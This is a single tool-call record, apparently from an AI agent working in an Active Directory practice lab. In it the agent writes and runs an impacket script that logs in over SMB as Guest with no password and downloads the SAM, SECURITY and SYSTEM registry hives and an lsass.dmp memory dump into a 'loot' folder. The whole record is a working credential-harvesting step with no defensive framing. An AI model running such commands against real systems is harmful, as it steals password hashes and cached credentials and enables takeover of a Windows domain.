# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"以 Guest 下载 SAM/SECURITY/SYSTEM hive 与 lsass.dmp","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"mkdir -p /tmp/goad/loot \u0026\u0026 cat \u003e /tmp/goad/dl.py \u003c\u003c'PY'\nfrom impacket.smbconnection import SMBConnection\nimport os, time\nip='192.168.56.22'\nfiles=['sam.hive','security.hive','system.hive','lsass.dmp']\nc=SMBConnection(ip, ip, sess_port=445, timeout=20); c.login('Guest','')\nfor f in files:\n    remote='/all/'+f\n    local='/tmp/goad/loot/'+f\n    t0=time.time()\n    with open(local,'wb') as fh:\n        c.getFile('all', f, fh.write)\n    print('%-14s %10d bytes in %.1fs -\u003e %s' % (f, os.path.getsize(local), time.time()-t0, local))\nc.logoff()\nPY\npython3 /tmp/goad/dl.py 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn'; echo '--- local files ---'; ls -l /tmp/goad/loot/","timeout":300},"identifier":"download_hives"}
```

